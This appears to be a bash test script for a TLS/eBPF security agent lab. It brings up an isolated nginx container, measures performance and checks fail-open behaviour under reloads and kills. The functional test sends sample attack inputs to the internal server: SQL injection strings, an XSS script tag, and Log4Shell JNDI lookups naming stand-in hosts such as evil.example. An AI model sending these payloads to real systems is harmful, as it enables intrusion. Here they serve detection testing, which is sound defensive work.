#!/bin/bash
# ARM64 lab on the DGX (own podman instance /srv/tyrosd only; no --privileged, no --pid=host, no foreign containers or networks).
# The helper runs INSIDE the nginx container (same pid namespace, same library file). usage on the DGX:
#   tls-dgx.sh up | func | perf | failopen | down
export PATH=/srv/tyrosd/bin:$PATH
S=/srv/tyrosd/src-tls
BIN=/t/release/tyrosecd
NET="--network tlsd-net"
CL="docker run --rm $NET --add-host web:10.99.55.10 tlsd-client"
CAPS="--cap-add SYS_ADMIN --cap-add BPF --cap-add PERFMON --cap-add SYS_RESOURCE --security-opt seccomp=unconfined --security-opt apparmor=unconfined"
helper() { # helper <secs> [args]  -> runs in the background in the nginx container, output /tmp/h.out
  docker exec tn24 sh -c "rm -f /tmp/h.out; nohup $BIN tls helper --secs $1 $2 > /tmp/h.out 2>&1 &"
  sleep 3
}
case "$1" in
up)
  docker network exists tlsd-net 2>/dev/null || docker network create --internal --subnet 10.99.55.0/24 tlsd-net >/dev/null
  (cd $S/agent/crates/tls/lab && docker build -q --network=host --memory 3g -t tlsd-nginx -f Dockerfile.nginx . && docker build -q --network=host --memory 3g -t tlsd-client -f Dockerfile.client .)
  docker rm -f tn24 >/dev/null 2>&1
  docker run -d --name tn24 $NET --ip 10.99.55.10 $CAPS --memory 2g --cpus 4 -v /sys/kernel/btf:/sys/kernel/btf:ro -v tls-target:/t:ro tlsd-nginx >/dev/null
  sleep 2; $CL curl -sk --http1.1 https://web/ ; docker exec tn24 sh -c "openssl version; uname -m"
  ;;
func)
  helper 24 --include-uri
  $CL bash -c '
    U=https://web
    curl -sk --http1.1 $U/plain -o /dev/null
    curl -sk --http1.1 -X POST -d "user=a&id=1 union select 1,2,3-- -&password=hunter2hunter2" $U/post -o /dev/null
    curl -sk --http1.1 -X POST -H "Content-Type: application/json" -d "{\"a\":{\"b\":\"<script>alert(1)</script>\"}}" $U/post -o /dev/null
    curl -sk --http1.1 -H "X-Api-Version: \${jndi:ldap://evil.example/a}" $U/h -o /dev/null
    curl -sk --http1.1 -X POST -H "Transfer-Encoding: chunked" -d "q=1 union select 1,2" $U/post -o /dev/null
    head -c 100000 /dev/zero | tr "\0" A > /tmp/big; curl -sk --http1.1 -X POST --data-binary @/tmp/big $U/post -o /dev/null
    curl -sk --http2 -X POST -d "q=1 union select 1,2,3-- -" $U/h2post -o /dev/null
    curl -sk --http2 -H "X-Test: \${jndi:ldap://h2.example/x}" $U/h2h -o /dev/null
    echo clients-done'
  sleep 22; docker exec tn24 sh -c 'cut -c1-330 /tmp/h.out'
  ;;
perf)
  DUR=20
  for md in none helper none helper; do
    [ $md = helper ] && helper 34
    WP=$(docker top tn24 -eo pid,args | awk '/worker/{print $1}')
    ticks() { s=0; for p in $WP; do set -- $(sed -E 's/^[0-9]+ \(.*\) //' /proc/$p/stat); s=$((s + ${12} + ${13})); done; echo $s; }
    t0=$(ticks)
    OUT=$($CL hey -z ${DUR}s -c 10 -q 100 -m POST -d "$(head -c 1024 /dev/zero | tr '\0' A)" https://web/post 2>&1)
    t1=$(ticks)
    echo "run $md POST1k 1000/s: nginx_cpu_ms=$(( (t1-t0)*10 )) ($(( (t1-t0)*10*100/(DUR*1000) ))% of one core)"
    echo "$OUT" | grep -E "Requests/sec|  50% in|  99% in|^  \[[0-9]{3}\]|Error" | sed 's/^ */   /'
    if [ $md = helper ]; then sleep 14; docker exec tn24 sh -c "grep '\"t\":\"stats\"' /tmp/h.out | tail -1 | cut -c1-700"; fi
  done
  ;;
failopen)
  helper 34
  ( $CL hey -z 24s -c 10 -q 100 -m POST -d "a=1&b=union select 1,2" https://web/post > /tmp/hey-dgx.txt 2>&1 ) &
  sleep 5;  docker exec tn24 nginx -s reload; echo "t=5 reload"
  sleep 4;  docker exec tn24 nginx -s reload; echo "t=9 reload"
  sleep 4;  docker exec tn24 nginx -s reload; echo "t=13 reload"
  sleep 3;  docker exec tn24 sh -c 'kill -9 $(pgrep -f "nginx: worker" | head -1)'; echo "t=16 kill -9 worker"
  wait
  grep -E "Requests/sec|^  \[[0-9]{3}\]|Error|dial|EOF" -A2 /tmp/hey-dgx.txt | head -12
  sleep 8; docker exec tn24 sh -c "grep '\"t\":\"stats\"' /tmp/h.out | tail -1 | cut -c1-600"
  echo "--- helper SIGKILL during load, then nginx must still answer:"
  helper 60
  ( $CL hey -z 8s -c 10 -q 100 https://web/ > /tmp/hey-dgx2.txt 2>&1 ) &
  sleep 3; docker exec tn24 sh -c 'kill -9 $(pgrep -f "tls helper" | head -1)'; echo "t=3 helper SIGKILL"
  wait
  grep -E "Requests/sec|^  \[[0-9]{3}\]|Error" /tmp/hey-dgx2.txt | head -4
  $CL curl -sk -o /dev/null -w "%{http_code}\n" https://web/
  ;;
down)
  docker rm -f tn24 >/dev/null 2>&1
  docker rmi -f tlsd-nginx tlsd-client >/dev/null 2>&1
  docker network rm tlsd-net >/dev/null 2>&1
  echo cleaned
  ;;
esac
